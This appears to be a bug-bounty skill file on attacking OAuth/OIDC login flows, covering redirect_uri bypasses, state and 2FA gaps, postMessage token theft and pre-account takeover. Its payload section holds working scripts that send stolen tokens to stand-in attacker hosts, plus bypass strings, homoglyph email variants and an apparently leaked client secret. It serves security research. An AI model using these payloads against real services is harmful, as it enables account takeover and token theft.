---
name: bb-oauth
description: "OAuth/OIDC: redirect-URI bypass, state and PKCE gaps, token leakage, pre-hijack."
---

# OAuth / OIDC & SSO — Bug Bounty Skill

## Overview

OAuth 2.0 and OpenID Connect are delegated-authorization protocols that let a third-party application
obtain tokens from an identity provider on a user's behalf, without handling the user's password. In
practice they are also how most applications implement "Sign in with Google/GitHub/Microsoft", so a
misconfiguration in the flow is an authentication bypass, not an authorization curiosity.

**The single most productive idea in this class:**

> *Every alternative login path is a separate auth system.* OAuth buttons, mobile apps, SSO, magic
> links, invites and staging environments each re-implement the checks — and each one misses at least
> one.

So when an application offers email/password **and** OAuth, you have two authentication implementations
to compare. Differences between them are the bugs: 2FA enforced on one and skipped on the other,
uniqueness checks on one and not the other, verification on one and not the other. This is where
account takeover lives.

**The classes of flaw, roughly by frequency in the wild:**

1. **Missing or unvalidated `state`** — the flow is not bound to the session that started it, enabling
   CSRF-style account linking and login CSRF.
2. **Weak `redirect_uri` validation** — the authorization code or token is delivered to the attacker.
   The classic ATO primitive.
3. **Unrestricted SSO with no allowlist** — any user of the identity provider can complete login,
   including for administrative or internal applications.
4. **`postMessage` without an origin check** — a token handed to any window that asks for it.
5. **Federated identity confusion** — the application resolves an account by a mutable, unverified
   attribute (usually email), so controlling that attribute means controlling the account.
6. **Inconsistent enforcement across login paths** — MFA skipped, uniqueness checks skipped,
   verification skipped.
7. **Insecure token storage** — an OAuth token in `localStorage`, readable by any XSS.

## Techniques & Methodology

### 1. Map every login path, then diff them

**Start from the discovery documents.** An OIDC/OAuth deployment publishes its own configuration, which
names every endpoint and supported feature — the fastest possible map of the flow:

```bash
curl -s "https://target.tld/.well-known/openid-configuration" | jq .
curl -s "https://target.tld/.well-known/oauth-authorization-server" | jq .
```

Read out of it: the authorization, token, userinfo and **JWKS** endpoints; the supported grant types and
response types; whether PKCE is advertised; and the registered scopes. The JWKS endpoint matters
especially — it is where the signing keys live, which is the input to the algorithm-confusion attack in
[auth_bypass.md](auth_bypass.md).

Then capture the authorization request and note which flow you are in, since the exploitable surface
differs:

```
response_type=code           -> authorization code
response_type=token          -> implicit (token in the fragment; check Referer leakage)
response_type=code+token     -> hybrid
code_challenge=...           -> PKCE present (check code_challenge_method=S256)
```

List all the ways in: email/password, each OAuth provider, SSO (Okta, Auth0, Entra), magic link, invite
acceptance, mobile app, staging environment. Then test each control on each path:

- Is 2FA enforced? A verified pattern: *logging in via OAuth skips the 2FA prompt entirely.*
- Is email verification required?
- Are uniqueness constraints enforced (can two accounts share an email)?
- Does the path consult the same account-resolution logic?

The mobile app and staging environments are the most common places a check is missing.

### 2. Test `state` and binding

Start a flow yourself and inspect the authorization URL before completing it.

- **Is `state` present?** If absent, the response is not bound to your session.
- **Is it validated on return?** Replay the callback with a `state` from a different session, an empty
  `state`, and no `state` at all.
- **Is it reusable?** A verified observation: the *same* `code` appeared in two different callback URLs
  differing only in the `state` suffix (`14281729::::cc` then `14281730::::cc`), which indicates the
  state was not a strong per-session nonce.

Missing or unvalidated `state` produces CSRF-shaped attacks on the *login*: a victim completing your
initiated flow gets their account linked to your identity.

### 3. Attack `redirect_uri` — the account-takeover primitive

Intercept the authorization request and change the callback. If the provider's validation is loose,
the code or token lands on your server.

```
# legitimate
...&redirect_uri=https://app.redacted.com/auth/oauthCallback&client_id=4jivia3ebm9mbpcj22i2n29pdi

# attacker-controlled
...&redirect_uri=https://attackersite.com/auth/oauthCallback&client_id=4jivia3ebm9mbpcj22i2n29pdi
```

Bypass shapes for a too-permissive allowlist:

```
redirect_uri=https://attacker.target.com                # subdomain you control, in the allowlist
redirect_uri=https://target.com@attacker.com            # userinfo
redirect_uri=https://target.com.attacker.com
redirect_uri=https://target.com/callback/../attacker
redirect_uri=https://target.com\@attacker.com
redirect_uri=https://target.com%2f@attacker.com
```

**The open-redirect laundering trick**, which is why open redirects on an allow-listed origin matter
so much:

```
redirect_uri=https://victim.com/redirect?url=attacker.com
```

The provider validates `victim.com` because it genuinely is allowed, and the allowed host then
redirects to `attacker.com`.

**Proving the takeover.** The confirmation is seeing the callback arrive with credentials:

```
https://app.redacted.com/auth/oauthCallback?state=afc167244e4216d28a652c4b3fb37651&code=7f7abb1ee5e44692884a20218ce798
```

Those `state` and `code` values are what logs a user in via SSO. If an attacker obtains them for a
victim — because the callback went to a URL they control — and the victim opens the attacker's link,
the victim is logged into the account those tokens belong to, or the attacker redeems the code and
takes the account.

A verified end-to-end version: hovering the "Login with Google" icon revealed the callback URL;
replacing `callbackUrl` with an attacker webhook initially errored (some validation existed); then
completing the flow with a test Google account redirected **not to the legitimate domain but to the
webhook URL, now carrying the access token in the query parameters.**

### 4. Test `postMessage` handlers for a missing origin check

This is a frequently missed ATO vector. A handshake that accepts messages from any origin will hand a
token to whoever asks.

```javascript
// Vulnerable Code in the Admin Panel
window.addEventListener('message', (event) => {
    // The fatal flaw: Accepting messages from ANY origin
    // Missing check: if (event.origin !== 'https://trusted-cms.com') return;

    if (event.data === 'get_token') {
        const stolenToken = localStorage.getItem('github_oauth_token');

        // Sending the token back to whatever window asked
        event.source.postMessage(stolenToken, event.origin);
    }
});
```

A verified exploitation: the CMS admin panel stored the GitHub OAuth token (with `repo` and `user`
scopes) in `localStorage`, and this handler returned it to any window requesting `get_token`. By
hosting a malicious page, the researcher opened the admin panel, intercepted the live token, and used
it externally to read and write to GitHub as the victim.

Test by reading the front-end for `addEventListener('message'` and checking for an `event.origin`
comparison. Then host a page that opens the target and posts `get_token`.

### 5. Look for unrestricted SSO — no allowlist

The flaw is not the integration but the absence of any authorization on *who* may use it. A verified
case: an application integrated LINE Login with **no allowlist, no domain restriction, and no RBAC** —
any of the provider's 200+ million users could complete the login. Combined with a leaked
`client_id`/`client_secret` from a front-end build, the researcher minted a token and then authenticated
to an internal survey API:

```http
POST /cst-as/smbindsjp-line/v1/lvjint/survey HTTP/2
Host: int.api.redacted.com
Content-Type: application/json
Authorization: Bearer <JWT_TOKEN>
Client_id: 4580fb32007a446ba34990cceda154f1
Client_secret: fE9f4Cd137Ac4468aF2df864E4056d55
Origin: https://admin-int.redacted.com
Referer: https://admin-int.redacted.com/
{"FirstName":"Cyber","LastName":"R","Department":"DIGITAL","isPreview":true,"Consent":true}
```

Note the second finding buried in that payload: the API accepted `"Consent": true` without backend
validation, meaning **legal consent records could be forged**. Read the body of any authenticated
request for client-asserted fields that should be server-determined.

### 6. Exploit federated identity confusion

The application resolves accounts using an attribute it does not control or verify. Chains to test:

- **`login_hint` / `login_email` override.** An OAuth parameter that changes which account the login
  resolves to.
- **Email-based resolution.** OAuth resolving accounts by a mutable email field, so changing the email
  on one identity moves the account.
- **Identity providers trusting unverified emails.** A provider that will mint an identity for an email
  address the user never proved they own. A verified framing: a G Suite trial claim on the victim's
  unregistered domain, after which the provider's login button mints an OAuth identity for an email the
  attacker never actually controlled.
- **Pre-account-takeover (pre-ATO) by squatting.** Register the victim's email before they sign up, then
  let their later OAuth login merge into credentials you control. The uniqueness checks fall to a whole
  zoo of variants:

```
trailing space
%00
%0a
a dotless-ı that folds to i
a punycode homograph
a MySQL collation where à equals a
Gmail dot-variants
case differences
```

Go further once squatted: pre-enable 2FA or create API keys on the squatted account — they survive the
victim's arrival. The reverse works too: invite with a "blank" email, then fill it in afterwards.

### 7. Account-linking and merge flaws

Linking is often the weakest part of the flow:

- **A verified case**: an account was created with a primary email, so logging in with a secondary
  email plus password failed — but logging in with the secondary email **via Google OAuth** succeeded,
  because the linking logic associated the OAuth identity with the account. The fix is to link to a
  *verified* identity; the bug is linking on an unverified one.
- Test whether linking requires proof of ownership of both identities.
- Test whether linking overwrites the primary email or grants access without confirmation.
- Test **account merge on first login with a matching email** — the classic OAuth merge flaw.

### 8. Test the 2FA boundary on the OAuth path

The most consistent finding across this class. Verified variants to test:

- Logging in via OAuth skips the 2FA prompt entirely.
- Changing the challenge mode in the request body downgrades it (`sms` → `email`).
- The backup-code path accepts a wrong password.
- Deleting one cookie mid-challenge promotes the pending pre-2FA session to fully logged in.
- A 2FA reset takes effect only after a delay unless the victim actively cancels — security degrading
  on inaction.

A verified full ATO: after 2FA was enabled on a Google OAuth account, the researcher found a feature
allowing a password to be **set on an OAuth-only account**, then logged in directly with email and
password, bypassing OAuth and its protections entirely. This affected every provider the site
supported — Google, GitHub, Microsoft, Bitbucket and Azure AD.

### 9. Check token storage and cross-environment reuse

- An OAuth token in `localStorage` is readable by any XSS on the origin — pair the two findings.
- A staging JWT that works in production, or a mobile-app token accepted by the web API, extends every
  other finding.
- A session cookie that is literally the user ID (`PROD_CAS_SESSION=1234`) means changing the number
  changes the user.
- ID tokens accepted without checking which client they were issued for means a token minted for *your*
  OAuth client authenticates against the victim's application.

## Payload / Script Library

Callback manipulation, before and after:

```
# legitimate
https://redacted.com/login?action=login&state=29f16a7e5c6f2b9970450b14a30f59d4&scope=&response_type=code&approval_prompt=auto&redirect_uri=https://app.redacted.com/auth/oauthCallback&client_id=4jivia3ebm9mbpcj22i2n29pdi

# attacker-controlled
https://redacted.com/login?action=login&state=29f16a7e5c6f2b9970450b14a30f59d4&scope=&response_type=code&approval_prompt=auto&redirect_uri=https://attackersite.com/auth/oauthCallback&client_id=4jivia3ebm9mbpcj22i2n29pdi
```

The credential-bearing callback that proves the takeover:

```
https://app.redacted.com/auth/oauthCallback?state=VALUE1&code=VALUE2
```

`postMessage` token-theft PoC, against a handler with no origin check:

```html
<script>
  const w = window.open('https://admin.victim.tld/dashboard');
  setTimeout(() => {
    w.postMessage('get_token', '*');
  }, 3000);
  window.addEventListener('message', e => {
    new Image().src = 'https://attacker.tld/collect?t=' + encodeURIComponent(e.data);
  });
</script>
```

Cross-origin `fetch` that steals the callback contents (when the callback is readable):

```javascript
var xhr = new XMLHttpRequest();
xhr.onload = reqListener;
xhr.open("POST", "https://www.target.com/passport/open/web/auth/?client_key=<KEY>&redirect_uri=<ATTACKER>&state=<STATE>");
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json");
xhr.send();

function reqListener() {
    location='//attacker.oastify.com/log?key='+this.responseText;
};
```

Null-byte and homoglyph variants for pre-ATO / uniqueness bypass:

```
REDACTED@company.com\u0000
victim@company.com             # trailing space
victim@company.com%0a
vıctim@company.com             # dotless i (U+0131)
victim@gmail.com  vs  v.ictim@gmail.com
```

Endpoints worth checking for missing authentication in the same app:

```javascript
this.unAuthPaths = [
  "/api/v1/users/active",
  "/api/v1/users/reset-password",   // <- no auth required
  "/oauth/token"
]
```

## Tools

- **Burp Suite** — intercept and edit the authorization request, the callback, and the token exchange.
  Repeater is enough for `redirect_uri` and `state` manipulation.
- **Browser DevTools** — the decisive tool for `postMessage` flaws and for reading the front-end code
  that handles tokens. Search the loaded scripts for `addEventListener('message'`, `localStorage`,
  `postMessage`.
- **A second account on each provider** — to test linking, merging, and the pre-ATO squat.
- **An OOB listener / webhook** — to receive the code or token and prove the callback reached you.
- **A malicious host you control, including a *subdomain* of the target if you have one** — a
  same-site PoC defeats more origin checks than a different domain.
- **jwt_tool / JWT decoders** — to inspect what the issued ID token actually claims, and whether the
  audience (`aud`) is validated.
- **The front-end bundle and source maps** — where leaked `client_id`/`client_secret` pairs, LIFF IDs
  and flow logic are found.

## Testing Checklist

- [ ] Enumerate every login and account-creation path, including mobile, SSO and staging.
- [ ] Diff the paths: 2FA, email verification, uniqueness, account-resolution logic.
- [ ] Inspect the authorization URL for `state` presence, strength and validation.
- [ ] Replay the callback with foreign, empty and missing `state`.
- [ ] Manipulate `redirect_uri` through the full bypass set.
- [ ] Chain an open redirect on an allow-listed host into `redirect_uri`.
- [ ] Confirm the callback reaches your listener with a code or token.
- [ ] Redeem a captured code at the legitimate callback before it expires.
- [ ] Grep the front-end for `postMessage` handlers and test for a missing origin check.
- [ ] Test SSO integrations for an allowlist / domain restriction / RBAC.
- [ ] Check for leaked `client_id` / `client_secret` in builds and bundles.
- [ ] Test `login_hint` / `login_email` and email-based account resolution.
- [ ] Test identity providers that mint identities for unverified emails.
- [ ] Attempt pre-ATO squatting with the null-byte, space, homoglyph and dot variants.
- [ ] Test account-linking and merge-on-first-login for ownership verification.
- [ ] Test whether OAuth login skips 2FA, and whether a password can be set on an OAuth-only account.
- [ ] Check where tokens are stored (localStorage vs HttpOnly cookie) and whether XSS can read them.
- [ ] Test cross-environment token reuse (staging → production, mobile → web).
- [ ] Inspect the ID token's `aud` and confirm the app validates it.

## Notes & Edge Cases

- **Every alternative login path is a separate auth system, and each misses at least one check.** This
  is the single most reliable heuristic in the class. When you find a flaw on one path, immediately test
  every other path for the same flaw.
- **The provider rarely validates emails; the application must.** An identity provider will happily mint
  an identity for an address the user never proved they own. If the application trusts that email,
  you own the account.
- **A `redirect_uri` that errors on a blatant replacement is not closed.** Validation may only check the
  prefix or the registered domain — work the bypass set, and check for an open redirect on the allowed
  host.
- **`postMessage` flaws are frequently overlooked** because they are invisible in the request log. Read
  the front-end; a handler that accepts any origin and returns a stored token is a complete ATO.
- **Authorization codes are short-lived.** If you capture one, redeem it immediately at the legitimate
  callback. A code that expires before you use it proves the leak but not the takeover.
- **`state` reuse is a real signal.** Seeing the same `code` across two callbacks with different `state`
  suffixes indicates the state is not a per-session nonce — worth pursuing as a CSRF/linking issue.
- **Watch for client-asserted fields in authenticated bodies.** `"Consent": true`, `"isVerified": true`,
  `"role": "admin"` accepted without server-side validation are their own findings, often in the same
  request as the auth issue. Two verified bugs frequently sit in one payload.
- **Severity depends on the data behind the login.** A verified unrestricted-SSO finding was initially
  rated High (8.2) and adjusted to Medium (6.5) because the impacted data was judged low-sensitivity.
  Establish what the access actually reaches before asserting severity.
- **An OAuth token in `localStorage` multiplies every XSS.** Report the storage as part of the XSS
  chain's impact rather than as a separate cosmetic issue.
- **Test the reverse of the role rule too.** An admin flow might require a role the OAuth path never
  checks, letting a standard provider account reach administrative functions.
- **Do not stop at the login.** The valuable part is usually what the resulting session can do —
  administrative tokens, internal APIs, PII. Follow the token.
